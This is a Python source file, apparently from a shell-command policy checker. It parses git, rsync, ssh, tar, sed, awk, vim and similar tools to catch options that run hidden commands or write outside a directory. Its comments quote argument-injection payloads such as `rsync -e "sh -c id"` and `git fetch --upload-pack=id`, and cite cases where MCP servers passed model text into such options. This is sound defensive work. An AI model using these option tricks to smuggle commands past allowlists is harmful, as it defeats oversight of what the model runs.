_GIT_CONFIG_HOMES = frozenset({"HOME", "XDG_CONFIG_HOME"})
#: Config keys that are a command git runs (``alias.*`` when it starts with ``!``); one list
#: with the ``git config`` reader in ``_git_remotes``.
_GIT_COMMAND_KEYS = GIT_COMMAND_KEYS
#: Config keys that change nothing git runs.
_GIT_SAFE_KEYS = _words(
    "user.name user.email color.* core.quotepath core.autocrlf core.safecrlf init.defaultbranch "
    "advice.* log.* column.* i18n.* pull.rebase push.default gc.auto protocol.version "
    "diff.renames status.* format.*"
)


def _git(argv: list[str]) -> tuple[list[str], list[Inner]]:
    """``git`` with its global options taken out, and the commands its ``-c`` keys run."""
    index, launched = _git_globals(argv, 0)
    return [argv[0], *argv[index:]], launched


def _git_globals(
    argv: list[str], start: int, ends: dict[int, int] | None = None
) -> tuple[int, list[Inner]]:
    """Where the words after the global options of the ``git`` at ``argv[start]`` begin,
    and the commands its ``-c`` keys run (1.2.1: read in place, so a rule matched at every
    word of a long line no longer copies the rest of the line at each). ``ends`` remembers,
    per option word, where its run ends: a reading from an option already passed stops
    there (``git -C git -C git ...`` read the rest of the line from every ``git``)."""
    launched: list[Inner] = []
    index = start + 1
    passed: list[int] = []
    while index < len(argv) and argv[index].startswith("-"):
        if ends is not None and index in ends:
            index = ends[index]
            break
        passed.append(index)
        arg = argv[index]
        name = arg.split("=", 1)[0] if arg.startswith("--") else arg[:2]
        if name == "--config-env":
            raise _Unanalyzable("its --config-env reads a value the policy cannot see")
        if name == "--exec-path" and "=" in arg:
            raise _Unanalyzable("its --exec-path changes where git finds its commands")
        if name == "-c":
            value, used = _option_value(argv, index)
            launched += _git_config(value)
            index += used
        elif name in _GIT_VALUE_OPTIONS:
            index += _option_value(argv, index)[1]
        elif arg in (*_GIT_FLAGS, "--exec-path"):
            index += 1
        else:
            raise _Unanalyzable(f"it passes {name}, an option the policy does not know")
    if ends is not None:
        ends.update(dict.fromkeys(passed, index))
    return index, launched


def _git_config(setting: str) -> list[Inner]:
    key, eq, value = setting.partition("=")
    key = key.lower()
    if not eq:
        raise _Unanalyzable(f"its -c {key} has no value")
    if any(fnmatch.fnmatchcase(key, pattern) for pattern in _GIT_COMMAND_KEYS):
        if key.startswith("alias."):
            raise _Unanalyzable("its -c defines an alias, which can stand for any command")
        return [value.removeprefix("!")]
    if any(fnmatch.fnmatchcase(key, pattern) for pattern in _GIT_SAFE_KEYS):
        return []
    raise _Unanalyzable(f"its -c sets {key}, which the policy cannot vouch for")


# ---------------------------------------------------------- options that name a program

# rsync -e, ssh -o ProxyCommand, tar -I and zip -TT name a program that runs although no
# rule names it: bagel-mcp's run_pipeline put model text into rsync's options
# (CVE-2026-138028, CWE-88), so `allow=("rsync *", "sh *")` admitted
# `rsync -e "sh -c id" a b:c`. The outer command stays a leaf its own rules judge; what
# its options run is followed as a wrapper's command is (0.10.39).


def _value_at(args: list[str], index: int, option: str) -> str:
    if index >= len(args):
        raise _Unanalyzable(f"its {option} has no value")
    return args[index]


def _long_option(
    word: str, names: tuple[str, ...], exact: tuple[str, ...] = (), shortest: int = 2
) -> tuple[str, str | None] | None:
    """The option in ``names`` a ``--NAME[=VALUE]`` word spells, and its attached value.

    GNU tar and zip take any unambiguous abbreviation of a long option, so a prefix of two
    letters or more is read as the option: an ambiguous one makes the program stop rather
    than run anything. A word that is exactly another option's name (``exact``: tar's
    ``--checkpoint``) is that option. ``shortest`` (1.3.1) is the shortest prefix read: the
    readers added in 1.3.1 pass 1, as getopt takes ``--o`` when only one option starts so.
    """
    name, eq, value = word[2:].partition("=")
    if not word.startswith("--") or len(name) < shortest or name in exact:
        return None
    full = name if name in names else next((o for o in names if o.startswith(name)), None)
    return None if full is None else (full, value if eq else None)


def _read_options(
    args: list[str],
    with_value: str,
    names: tuple[str, ...] = (),
    *,
    exact: tuple[str, ...] = (),
    permute: bool = True,
    optional: str = "",
    optional_names: tuple[str, ...] = (),
    seen: list[str] | None = None,
    shortest: int = 2,
) -> tuple[list[tuple[str, str]], int]:
    """getopt's reading of ``args``: each short option in ``with_value`` (``-X``) and each
    long option in ``names``, with its value, in order; and where reading stopped.

    A short option's value is the rest of its cluster (``-oKey=v``) or the next word
    (``-avze CMD``); a long one's follows ``=`` or is the next word. An option whose value
    is optional (``optional``, ``optional_names``: ``man -Hfirefox``, ``--html=firefox``)
    takes only an attached one, ``""`` without. ``--`` ends the options, and so does the
    first operand when ``permute`` is False (ssh); rsync, tar and zip read options after
    their operands too. ``seen`` receives each word read where an option could be, without
    an attached value: an option word up to its value, and each operand (0.11.0).
    """
    found: list[tuple[str, str]] = []
    noted: list[str] = [] if seen is None else seen
    index = 0
    while index < len(args):
        word = args[index]
        if word == "--":
            return found, index + 1
        if word.startswith("--"):
            long = _long_option(word, (*names, *optional_names), exact, shortest)
            noted.append(word.split("=", 1)[0] if long is not None else word)
            if long is not None:
                value = long[1]
                if value is None and long[0] in optional_names:
                    value = ""
                elif value is None:
                    index += 1
                    value = _value_at(args, index, word)
                found.append((long[0], value))
        elif word.startswith("-") and len(word) > 1:
            for position, letter in enumerate(word[1:], start=1):
                if letter in optional:
                    found.append((f"-{letter}", word[position + 1 :]))
                    noted.append(word[: position + 1])
                    break
                if letter in with_value:
                    noted.append(word[: position + 1])
                    value = word[position + 1 :]
                    if not value:
                        index += 1
                        value = _value_at(args, index, f"-{letter}")
                    found.append((f"-{letter}", value))
                    break
            else:
                noted.append(word)
        elif not permute:
            noted.append(word)
            return found, index
        else:
            noted.append(word)
        index += 1
    return found, index


#: Short options that take a value, from each program's synopsis: rsync (samba rsync(1);
#: ``-e`` is the remote shell), OpenSSH's ssh, scp and sftp, GNU tar (``-I`` a compress
#: program, ``-F`` a script run after each volume).
_RSYNC_VALUE_LETTERS = "eBfTM@"
_SSH_VALUE_LETTERS = "BbcDEeFIiJLlmOoPpRSWw"
_SCP_VALUE_LETTERS = "cDFiJloPSX"
_SFTP_VALUE_LETTERS = "BbcDFiJloPRSsX"
_TAR_VALUE_LETTERS = "bCFfgHIKLNTVX"
#: GNU tar's long options whose value is a command it runs.
_TAR_COMMAND_OPTIONS = (
    "to-command",
    "use-compress-program",
    "checkpoint-action",
    "info-script",
    "new-volume-script",
    "rsh-command",
    "rmt-command",
)
#: ssh_config keys whose value is a command ssh runs here (ssh_config(5)).
_SSH_COMMAND_KEYS = frozenset({"proxycommand", "localcommand", "knownhostscommand"})
#: What OpenSSH's config reader splits a line at (misc.h ``WHITESPACE``).
_SSH_WHITESPACE = " \t\r\n"


def _rsync(argv: list[str]) -> list[Inner]:
    """What rsync's ``-e`` / ``--rsh`` (its remote shell) and ``--rsync-path`` (run on the
    remote end through a shell) launch, each as a line. Other options are not checked."""
    found, _ = _read_options(argv[1:], _RSYNC_VALUE_LETTERS, ("rsh", "rsync-path"))
    return [value for option, value in found if option in ("-e", "rsh", "rsync-path")]


def _strdelim(text: str) -> tuple[str | None, str]:
    """OpenSSH's ``strdelim()``: a config line's first token and the rest. The token ends at
    whitespace or at one ``=`` (``Key=Value``, ``Key = Value``, ``Key Value``); a ``"``
    starts a quoted part that ends it (``Proxy"Command" x`` is ``ProxyCommand``). None for an
    unclosed quote."""
    stop = next((i for i, char in enumerate(text) if char in _SSH_WHITESPACE + '"='), None)
    if stop is None:
        return text, ""
    if text[stop] == '"':
        text = text[:stop] + text[stop + 1 :]
        close = text.find('"', stop)
        if close == -1:
            return None, ""
        return text[:close], text[close + 1 :].lstrip(_SSH_WHITESPACE)
    rest = text[stop + 1 :].lstrip(_SSH_WHITESPACE)
    if text[stop] != "=" and rest.startswith("="):
        rest = rest[1:].lstrip(_SSH_WHITESPACE)
    return text[:stop], rest


def _ssh_config_line(setting: str) -> tuple[str, str] | None:
    """An ``-o`` setting read as ssh reads a config line (readconf.c): its keyword, in lower
    case, and the rest of the line. The keyword may follow whitespace or one ``=`` and hold a
    quoted part (``=ProxyCommand x``, ``"ProxyCommand" x``); until 0.11.0 a pattern read
    neither, so ``-o 'Proxy"Command" sh -c id'`` was never followed. None for a line ssh
    ignores: an empty keyword, a comment, an unclosed quote."""
    keyword, rest = _strdelim(setting.rstrip(_SSH_WHITESPACE + "\f"))
    if keyword == "":
        keyword, rest = _strdelim(rest)
    if not keyword or keyword.startswith("#"):
        return None
    return keyword.lower(), rest.lstrip(_SSH_WHITESPACE)


def _ssh_words(text: str) -> list[str] | None:
    """OpenSSH's ``argv_split()``: the words of a config value, split at spaces and tabs,
    ``"`` and ``'`` quoting, ``\\`` escaping a quote, a backslash or (unquoted) a space, and
    a ``#`` starting a word ending the line. None for an unclosed quote."""
    words: list[str] = []
    index = 0
    while index < len(text):
        if text[index] in " \t":
            index += 1
            continue
        if text[index] == "#":
            break
        word: list[str] = []
        quote = ""
        while index < len(text):
            char = text[index]
            following = text[index + 1 : index + 2]
            if (
                char == "\\"
                and following
                and (following in "'\"\\" or (not quote and following == " "))
            ):
                word.append(following)
                index += 1
            elif not quote and char in " \t":
                break
            elif not quote and char in "\"'":
                quote = char
            elif quote and char == quote:
                quote = ""
            else:
                word.append(char)
            index += 1
        if quote:
            return None
        words.append("".join(word))
    return words


def _ssh_setting(setting: str) -> list[Inner]:
    """What one ``-o`` setting runs, its keyword read as ssh reads it (:func:`_ssh_config_line`):
    a line for ProxyCommand (but ``none``), LocalCommand and KnownHostsCommand (the rest of
    the line, after any whitespace and ``=``), the program XAuthLocation names. A PKCS#11 or
    security-key library is code no rule reads: refused."""
    line = _ssh_config_line(setting)
    if line is None:
        return []
    key, rest = line
    if key in _SSH_COMMAND_KEYS:
        value = rest.lstrip(_SSH_WHITESPACE + "=")
        return [] if not value or (key == "proxycommand" and value.lower() == "none") else [value]
    words = _ssh_words(rest) or [""]
    if key == "xauthlocation":
        return [[words[0]]] if words[0] else []
    if key in ("pkcs11provider", "securitykeyprovider") and words[0].lower() not in (
        "none",
        "internal",
    ):
        raise _Unanalyzable(f"its -o {key} loads a library the policy cannot see")
    return []


def _ssh_options(found: list[tuple[str, str]], program: str) -> list[Inner]:
    """What ssh's, scp's or sftp's options launch. ``-F`` reads a config file that can set
    ProxyCommand, so only ``-F /dev/null`` and ``-F none`` are followed."""
    launched: list[Inner] = []
    for option, value in found:
        if option == "-o":
            launched += _ssh_setting(value)
        elif option == "-F" and value not in ("/dev/null", "none"):
            raise _Unanalyzable("its -F reads a config file the policy cannot see")
        elif option == "-I" and program == "ssh":
            raise _Unanalyzable("its -I loads a PKCS#11 library the policy cannot see")
        elif option == "-S" and program != "ssh":
            launched.append([value])  # scp / sftp: the program to connect with
        elif option == "-D" and program != "ssh":
            # a local SFTP server: scp names a program, sftp a command with arguments
            launched.append([value] if program == "scp" else value)
    return launched


def _ssh_found(
    argv: list[str], program: str, seen: list[str] | None = None
) -> list[tuple[str, str]]:
    """ssh's, scp's or sftp's options with their values. ssh reads options before the
    destination and again after it, up to the remote command, whose words a remote shell
    runs (``ssh`` stays in ``_RUNS_ARGUMENTS_AS_SHELL``); scp and sftp read them anywhere.
    ``seen`` as for :func:`_read_options`."""
    args = argv[1:]
    if program in ("scp", "sftp"):
        letters = _SCP_VALUE_LETTERS if program == "scp" else _SFTP_VALUE_LETTERS
        return _read_options(args, letters, seen=seen)[0]
    found, host = _read_options(args, _SSH_VALUE_LETTERS, permute=False, seen=seen)
    if host < len(args):
        rest = args[host + 1 :]
        found += _read_options(rest, _SSH_VALUE_LETTERS, permute=False, seen=seen)[0]
    return found


def _ssh(argv: list[str]) -> list[Inner]:
    return _ssh_options(_ssh_found(argv, "ssh"), "ssh")


def _scp(argv: list[str]) -> list[Inner]:
    return _ssh_options(_ssh_found(argv, "scp"), "scp")


def _sftp(argv: list[str]) -> list[Inner]:
    return _ssh_options(_ssh_found(argv, "sftp"), "sftp")


#: bsdtar's short options that take a value (libarchive bsdtar(1)): ``-s`` is its name
#: substitution, where GNU tar's ``-s`` is ``--same-order``.
_BSDTAR_VALUE_LETTERS = "bCfITXs"
#: GNU tar's and bsdtar's long options that keep a member's leading ``/`` and ``..``.
_TAR_UNCONTAINED = ("absolute-names", "absolute-paths", "insecure")


def _short_flags(args: list[str], with_value: str) -> set[str]:
    """The short options getopt reads as flags in ``args``, up to ``--``: each cluster's
    letters before one that takes a value (whose value is the rest, or the next word)."""
    flags: set[str] = set()
    index = 0
    while index < len(args) and args[index] != "--":
        word = args[index]
        if word.startswith("-") and not word.startswith("--"):
            for position, letter in enumerate(word[1:], start=1):
                if letter in with_value:
                    index += 0 if word[position + 1 :] else 1
                    break
                flags.add(letter)
        index += 1
    return flags


def _tar(argv: list[str]) -> list[Inner]:
    """What GNU tar's options run, each as a line: ``--to-command``, ``-I`` /
    ``--use-compress-program``, ``--checkpoint-action=exec=``, ``-F`` / ``--info-script`` /
    ``--new-volume-script``, ``--rsh-command`` and ``--rmt-command``, long ones abbreviated
    or not. In the old style (``tar xIf p a.tar``) the first word's letters take the next
    words in order: an ``I`` or ``F`` there is refused rather than matched up.

    Since 0.10.40 the options that let a member leave the directory are refused too:
    ``-P`` / ``--absolute-names`` (bsdtar ``--absolute-paths`` / ``--insecure``), in any
    mode, and a ``--transform`` (GNU) or ``-s`` (bsdtar, and ``tar``, which may be
    bsdtar) whose replacement starts with ``/`` or holds a ``..`` segment."""
    program = _program(argv[0])
    first = argv[1] if len(argv) > 1 and not argv[1].startswith("-") else ""
    if {"I", "F"} & set(first):
        raise _Unanalyzable("its first word gives I or F a command the policy cannot place")
    if "P" in first:
        raise _Unanalyzable(_TAR_ABSOLUTE)
    if "s" in first and program != "gtar":
        raise _Unanalyzable("its first word gives s, bsdtar's renaming, a pattern it cannot place")
    found, _ = _read_options(
        argv[1:],
        _TAR_VALUE_LETTERS,
        (*_TAR_COMMAND_OPTIONS, "transform", "xform"),
        exact=("checkpoint",),
    )
    launched: list[Inner] = []
    for option, value in found:
        if option != "checkpoint-action" and option in ("-I", "-F", *_TAR_COMMAND_OPTIONS):
            launched.append(value)
        elif option == "checkpoint-action" and value.startswith("exec="):
            launched.append(value.removeprefix("exec="))
        elif option in ("transform", "xform"):
            _refuse_escaping(value, option)
    flags = _short_flags(argv[1:], _TAR_VALUE_LETTERS)
    if program != "gtar":  # read again as bsdtar reads it: `tar` may be bsdtar
        for option, value in _read_options(argv[1:], _BSDTAR_VALUE_LETTERS)[0]:
            if option == "-s":  # unreadable: bsdtar refuses it, GNU reads a flag
                _refuse_escaping(value, option, strict=program == "bsdtar")
        flags |= _short_flags(argv[1:], _BSDTAR_VALUE_LETTERS)
    words = argv[1 : argv.index("--")] if "--" in argv else argv[1:]
    if "P" in flags or any(_long_option(w, _TAR_UNCONTAINED) for w in words):
        raise _Unanalyzable(_TAR_ABSOLUTE)
    return launched


_TAR_ABSOLUTE = "its -P keeps a member's leading / and .., so it can write outside the directory"


def _refuse_escaping(expression: str, option: str, *, strict: bool = True) -> None:
    """Refuse a tar renaming whose replacement starts with ``/`` or holds a ``..`` segment,
    and (``strict``) one that cannot be read."""
    shown = option if option.startswith("-") else f"--{option}"
    try:
        replacements = substitution_replacements(expression, leading_s=option != "-s")
    except ValueError as exc:
        if not strict:
            return
        raise _Unanalyzable(f"its {shown} expression cannot be read") from exc
    if any(r.startswith("/") or ".." in r.split("/") for r in replacements):
        raise _Unanalyzable(f"its {shown} can rename a member to an absolute path or ..")


def _zip(argv: list[str]) -> list[Inner]:
    """The command zip's ``-TT`` / ``--unzip-command`` tests the archive with, as a line.
    zip reads options after its files, takes ``-TTcmd`` and ``-TT=cmd``, and abbreviates
    long options."""
    launched: list[Inner] = []
    index = 1
    while index < len(argv):
        word = argv[index]
        long = _long_option(word, ("unzip-command",))
        cut = word.find("TT", 1) if word.startswith("-") and not word.startswith("--") else -1
        if long is not None or cut > 0:
            value = long[1] if long is not None else word[cut + 2 :].removeprefix("=")
            if not value:
                index += 1
                value = _value_at(argv, index, word if long is not None else "-TT")
            launched.append(value)
        index += 1
    return launched


# ------------------------------------------- git subcommands and filters that run commands

# A git subcommand's own options can name a program git runs or a file it writes:
# codebase-memory-mcp put model text into git's options (CVE-2026-114496, CWE-88), and
# `git fetch --upload-pack=id origin` runs `id`, as Anthropic's mcp-server-git did with
# CVE-2025-68144. sed, awk, man, tcpdump and vim run commands the same way, from their
# scripts or options (0.10.40). The outer command stays a leaf its own rules judge.


@dataclass
class _Found:
    """What one command's options launch (lines or argvs), and the files they name to
    write, each as ``(option, target)`` for the redirect check."""

    launched: list[Inner] = field(default_factory=list)
    writes: list[tuple[str, str]] = field(default_factory=list)


#: Per subcommand: its short options that take a value (so a cluster reads as git's
#: parse-options reads it), and the options that name a program it runs (``line``, run by
#: a shell; ``program``, a path), a config setting (``config``, judged as ``git -c``), a
#: template directory (``template``, refused), a file it writes (``write``) or a directory
#: it writes patches into (``directory``). Spellings from ``git <subcommand> -h`` (git
#: 2.56.1); ``ls-remote -u`` is from older gits (2.56.1 says "unknown switch").
_GIT_SUBCOMMANDS: dict[str, tuple[str, dict[str, str]]] = {
    "fetch": ("jo", {"upload-pack": "line"}),
    "pull": ("sXo", {"upload-pack": "line"}),
    "ls-remote": ("ou", {"upload-pack": "line", "exec": "line", "-u": "line"}),
    "clone": (
        "jobuc",
        {"upload-pack": "line", "-u": "line", "config": "config", "-c": "config"}
        | {"template": "template"},
    ),
    "init": ("b", {"template": "template"}),
    "init-db": ("b", {"template": "template"}),
    "push": ("o", {"receive-pack": "line", "exec": "line"}),
    "archive": ("o", {"exec": "line", "output": "write", "-o": "write"}),
    "difftool": ("tx", {"extcmd": "line", "-x": "line"}),
    "rebase": ("xsX", {"exec": "line", "-x": "line"}),
    "format-patch": (
        "ov",
        {"output-directory": "directory", "-o": "directory"} | {"output": "write"},
    ),
    "send-email": (
        "",
        {"sendmail-cmd": "line", "to-cmd": "line", "cc-cmd": "line", "header-cmd": "line"}
        | {"smtp-server": "program"},
    ),
}
#: Subcommands that take diff options, whose ``--output`` is the file the diff goes to.
_GIT_DIFF_COMMANDS = frozenset(
    {"diff", "diff-tree", "diff-index", "diff-files", "log", "show", "whatchanged"}
)


def _as_line(words: list[str]) -> str:
    """``words`` as git runs them through a shell: the first read as shell text, the rest
    passed as arguments (``bisect run``, ``submodule foreach``)."""
    return " ".join([words[0], *(shlex.quote(word) for word in words[1:])])


def _git_subcommand(words: list[str]) -> _Found:
    """What ``git SUBCOMMAND ...`` (global options already out) runs or writes through its
    own options: ``--upload-pack`` / ``-u``, ``--receive-pack`` / ``--exec``,
    ``difftool -x``, ``rebase --exec``, ``bisect run``, ``submodule foreach``, ``grep -O``,
    ``send-email``'s commands, ``clone -c``; ``--output`` and ``format-patch -o`` are
    writes. ``--template`` and ``--ext-diff`` are refused."""
    found = _Found()
    if len(words) < 2:
        return found
    sub, args = words[1], words[2:]
    _refuse_ext_diff(args)
    if sub == "bisect":
        if args[:1] == ["run"] and len(args) > 1:
            found.launched.append(_as_line(args[1:]))
        return found
    if sub == "submodule":
        found.launched += _submodule_foreach(args)
        return found
    if sub == "config":
        # A command key written for later runs is judged now, as `git -c` sets it (0.18.3).
        try:
            found.launched += [line.removeprefix("!") for line in git_config_commands(args)]
        except ValueError as exc:
            raise _Unanalyzable(str(exc)) from None
        return found
    if sub == "grep":
        pagers, _ = _read_options(
            args, "ABCefm", optional="O", optional_names=("open-files-in-pager",)
        )
        found.launched += [
            value for option, value in pagers if value and option in ("-O", "open-files-in-pager")
        ]
        return found
    spec = _GIT_SUBCOMMANDS.get(sub)
    if spec is None and sub in _GIT_DIFF_COMMANDS:
        spec = ("", {"output": "write"})
    if spec is None:
        return found
    letters, kinds = spec
    names = tuple(name for name in kinds if not name.startswith("-"))
    for option, value in _read_options(args, letters, names)[0]:
        kind = kinds.get(option)
        shown = option if option.startswith("-") else f"--{option}"
        if kind == "line":
            found.launched.append(value)
        elif kind == "program" and value.startswith("/"):
            found.launched.append([value])  # a sendmail-like program, not a host
        elif kind == "config":
            found.launched += _git_config(value)
        elif kind == "template" and value:
            raise _Unanalyzable("its --template installs hooks the policy cannot see")
        elif kind == "write":
            found.writes.append((shown, value))
        elif kind == "directory":
            found.writes.append((shown, posixpath.join(value, "0001.patch")))
    return found


def _refuse_ext_diff(args: list[str]) -> None:
    """Refuse ``--ext-diff`` (the last of it and ``--no-ext-diff`` wins): it runs the
    ``diff.external`` program set in config, which no rule reads. A plain ``git diff``
    also runs it when config sets one; that stays allowed, or every ``git diff`` would be
    refused."""
    on = False
    for word in args:
        if word == "--":
            break
        if word == "--no-ext-diff":
            on = False
        elif _long_option(word, ("ext-diff",)) is not None:
            on = True
    if on:
        raise _Unanalyzable("its --ext-diff runs the diff.external program set in config")


def _submodule_foreach(args: list[str]) -> list[Inner]:
    """The command ``git submodule [--quiet] foreach [--recursive] CMD...`` runs."""
    index = 0
    while index < len(args) and args[index].startswith("-"):
        index += 1
    if args[index : index + 1] != ["foreach"]:
        return []
    index += 1
    while index < len(args) and args[index] in ("--recursive", "-q", "--quiet", "--"):
        index += 1
    return [_as_line(args[index:])] if index < len(args) else []


def _sed(argv: list[str]) -> list[Inner]:
    """Refuse a sed script that runs a command (``e``, ``s///e``), writes a file (``w``,
    ``W``, ``s///w``) or reads one (``r``, ``R``), or that the policy cannot see (``-f``)
    or read. ``--sandbox`` (GNU sed rejects all of those itself) clears it.

    The script is every ``-e`` value, else the first operand. BSD sed's ``-i`` takes the
    next word as its suffix (``sed -i '' SCRIPT``) and its ``-l`` is a flag, so the word a
    GNU reading would skip is read too, and refused only when it reads as a script."""
    args = argv[1:]
    expressions: list[str] = []
    operands: list[str] = []
    lenient: list[str] = []  # a script only under BSD sed's reading
    script_file = sandbox = bare_suffix = False
    index = 0
    while index < len(args):
        word = args[index]
        if word == "--":
            operands += args[index + 1 :]
            break
        if word.startswith("--"):
            long = _long_option(word, _SED_LONG)
            name, value = long if long is not None else ("", None)
            if name in ("expression", "file", "line-length") and value is None:
                index += 1
                value = _value_at(args, index, word)
            if name == "expression" and value is not None:
                expressions.append(value)
            script_file = script_file or name == "file"
            sandbox = sandbox or name == "sandbox"
        elif word.startswith("-") and len(word) > 1:
            for position, letter in enumerate(word[1:], start=1):
                rest = word[position + 1 :]
                if letter in "efl":
                    value = rest
                    if not value:
                        index += 1
                        value = _value_at(args, index, f"-{letter}")
                    if letter == "e":
                        expressions.append(value)
                    elif letter == "f":
                        script_file = True
                    elif not value.isdigit():
                        lenient.append(value)
                    break
                if letter in "iI":
                    bare_suffix = bare_suffix or not rest
                    break
        else:
            operands.append(word)
        index += 1
    if sandbox:
        return []
    if script_file:
        raise _Unanalyzable("its -f reads a sed script the policy cannot see")
    if expressions:
        _sed_refuse("\n".join(expressions), strict=True)
    elif bare_suffix and len(operands) > 1 and operands[0][:1] in ("", "."):
        _sed_refuse(operands[1], strict=True)
        lenient.append(operands[0])
    elif operands:
        _sed_refuse(operands[0], strict=True)
    for text in lenient:
        _sed_refuse(text, strict=False)
    return []


_SED_LONG = ("expression", "file", "sandbox", "line-length", "in-place")


def _sed_refuse(script: str, *, strict: bool) -> None:
    try:
        found = sed_commands(script)
    except ValueError as exc:
        if strict:
            raise _Unanalyzable(f"its sed script cannot be read ({exc})") from exc
        return
    if "e" in found:
        raise _Unanalyzable("it runs a command from its script (sed e)")
    if found & {"w", "W"}:
        raise _Unanalyzable("it writes a file from its script (sed w)")
    if found & {"r", "R"}:
        raise _Unanalyzable("it reads a file from its script (sed r)")


#: gawk's long options (also spelled ``-W name``, as mawk spells its own), and those of
#: them that take a value.
_AWK_LONG = (
    *("field-separator", "assign", "file", "source", "include", "load", "exec", "sandbox"),
    *("dump-variables", "debug", "lint", "profile", "pretty-print"),
)
_AWK_LONG_VALUES = frozenset(_AWK_LONG[:7])


def _awk(argv: list[str]) -> _Found:
    """Refuse an awk program that runs a command (``system()``, a pipe, gawk's ``|&``) or
    loads code (gawk's ``@``, ``-f``, ``-i``, ``-l``, ``-E``, mawk's ``-W exec``); a file
    ``print >`` names is a write. gawk's ``--sandbox`` (``-S``, ``-W sandbox``) clears it:
    only for ``gawk``, since BWK awk (macOS) ignores an option it does not know and runs
    the program anyway. With ``-e`` / ``--source``, another awk may read the first operand
    as the program, so it is read too."""
    args = argv[1:]
    texts: list[str] = []
    operands: list[str] = []
    unseen: list[str] = []
    sandbox = False
    index = 0
    while index < len(args):
        word = args[index]
        if word == "--":
            operands += args[index + 1 :]
            break
        if word.startswith("--") or word.startswith("-W"):
            spelled = word
            if not word.startswith("--"):
                if not word[2:]:
                    index += 1
                spelled = "--" + (word[2:] or _value_at(args, index, "-W"))
            long = _long_option(spelled, _AWK_LONG)
            name, value = long if long is not None else ("", None)
            if name in _AWK_LONG_VALUES and value is None:
                index += 1
                value = _value_at(args, index, spelled)
            if name == "source" and value is not None:
                texts.append(value)
            elif name in ("file", "include", "load", "exec"):
                unseen.append(f"--{name}")
            sandbox = sandbox or name == "sandbox"
        elif word.startswith("-") and len(word) > 1:
            for position, letter in enumerate(word[1:], start=1):
                if letter in "FvfeilE":
                    value = word[position + 1 :]
                    if not value:
                        index += 1
                        value = _value_at(args, index, f"-{letter}")
                    if letter == "e":
                        texts.append(value)
                    elif letter in "filE":
                        unseen.append(f"-{letter}")
                    break
                if letter in "dDopL":
                    break  # an optional value, attached
                sandbox = sandbox or letter == "S"
        else:
            operands.append(word)
        index += 1
    found = _Found()
    if sandbox and _program(argv[0]) == "gawk":
        return found
    if unseen:
        raise _Unanalyzable(f"its {unseen[0]} runs awk code the policy cannot see")
    for text in texts or operands[:1]:
        _awk_read(text, found, strict=True)
    if texts and _program(argv[0]) != "gawk":
        for text in operands[:1]:
            _awk_read(text, found, strict=False)
    return found


def _awk_read(program: str, found: _Found, *, strict: bool) -> None:
    try:
        effects = awk_effects(program)
    except ValueError as exc:
        if strict:
            raise _Unanalyzable(f"its awk program cannot be read ({exc})") from exc
        return
    if effects.runs is not None:
        raise _Unanalyzable(f"it runs inline code (awk {effects.runs})")
    if effects.unplaced:
        raise _Unanalyzable("it writes to a file it names only when it runs (awk print >)")
    found.writes += [("print >", target) for target in effects.writes]


def _man(argv: list[str]) -> list[Inner]:
    """What man's ``-P`` / ``--pager`` and ``-H`` / ``--html`` (man-db: the browser,
    attached only) run, each as a line. ``-C`` / ``--config-file`` reads a man-db config,
    which can define the pager: refused."""
    found, _ = _read_options(
        argv[1:],
        "CLMPRSEemprs",
        ("pager", "config-file"),
        optional="HTX",
        optional_names=("html",),
    )
    launched: list[Inner] = []
    for option, value in found:
        if option in ("-P", "pager") or (option in ("-H", "html") and value):
            launched.append(value)
        elif option in ("-C", "config-file"):
            raise _Unanalyzable("its -C reads a config file the policy cannot see")
    return launched


def _tree(argv: list[str]) -> _Found:
    """The file ``tree -o FILE`` (``--output``, attached ``-oFILE``, or ``o`` in a cluster)
    writes its listing to (peggco/pegg#210): judged as a ``>`` target. A value the cluster
    leaves to the next word is that word."""
    writes: list[tuple[str, str]] = []
    words = argv[1:]
    for index, word in enumerate(words):
        following = words[index + 1] if index + 1 < len(words) else ""
        name, eq, value = word.partition("=")
        if word == "--":
            break
        if name == "--output":
            writes.append(("--output", value if eq else following))
        elif word.startswith("-") and not word.startswith("--") and "o" in word[1:]:
            writes.append(("-o", word[word.index("o", 1) + 1 :] or following))
    return _Found([], [(option, target or "$") for option, target in writes])


def _tcpdump(argv: list[str]) -> list[Inner]:
    """The program tcpdump's ``-z`` runs on each rotated file (an argv: tcpdump execs it).
    macOS tcpdump's ``-k`` takes only an attached value."""
    found, _ = _read_options(argv[1:], "BCEFGMQTVWZcijmrswyz", optional="k")
    return [[value] for option, value in found if option == "-z"]


#: vim, Neovim and vi's family, which run editor commands from their options.
_VIM_PROGRAMS = (
    *("vim", "vi", "nvi", "nvim", "view", "gvim", "gview", "rvim", "rview", "evim", "eview"),
    *("vimdiff", "gvimdiff", "ex"),
)


def _vim(argv: list[str]) -> list[Inner]:
    """Refuse the options that run editor commands (``-c``, ``--cmd``, ``+cmd``, ``-S``,
    ``-s``, ``--remote-send``, ``--remote-expr``, Neovim's ``-l``), load a vimrc other than
    ``NONE`` (``-u``, ``-U``) or read commands from stdin (``-e``, ``-E``, ``ex``).
    ``+``, ``+N`` and ``+/pattern`` only move the cursor. Keys piped into a plain ``vim``
    are not read: the policy does not see stdin."""
    program = _program(argv[0])
    if program == "ex":
        raise _Unanalyzable("it reads editor commands from stdin (ex)")
    args = argv[1:]
    index = 0
    while index < len(args) and args[index] != "--":
        word = args[index]
        if word.startswith("+"):
            command = word[1:]
            if command and not command.isdigit() and not command.startswith("/"):
                raise _Unanalyzable("it runs editor commands (+cmd)")
        elif word.split("=", 1)[0] in ("--cmd", "--remote-send", "--remote-expr"):
            raise _Unanalyzable(f"it runs editor commands ({word.split('=', 1)[0]})")
        elif word.startswith("-") and not word.startswith("--"):
            index += _vim_cluster(word, args, index, program)
        index += 1
    return []


def _vim_cluster(word: str, args: list[str], index: int, program: str) -> int:
    """Read one short-option cluster; the number of following words its value took."""
    for position, letter in enumerate(word[1:], start=1):
        rest = word[position + 1 :]
        if letter in "cSs":
            raise _Unanalyzable(f"it runs editor commands (-{letter})")
        if letter in "eE":
            raise _Unanalyzable(f"it reads editor commands from stdin (-{letter})")
        if letter == "l" and program == "nvim":
            raise _Unanalyzable("it runs a Lua script (nvim -l)")
        if letter in "uU":
            value = rest or _value_at(args, index + 1, f"-{letter}")
            if value not in ("NONE", "NORC", "DEFAULTS"):
                raise _Unanalyzable(f"its -{letter} loads a vimrc the policy cannot see")
            return 0 if rest else 1
        if letter in "TtqiwW":
            return 0 if rest else 1
        if letter in "VoOp":
            return 0  # an optional value, attached
    return 0


#: Programs whose options can name a program to run, and the reader that finds it.
#: A signal ``trap`` takes alone (``trap INT`` resets it), never a line to run.
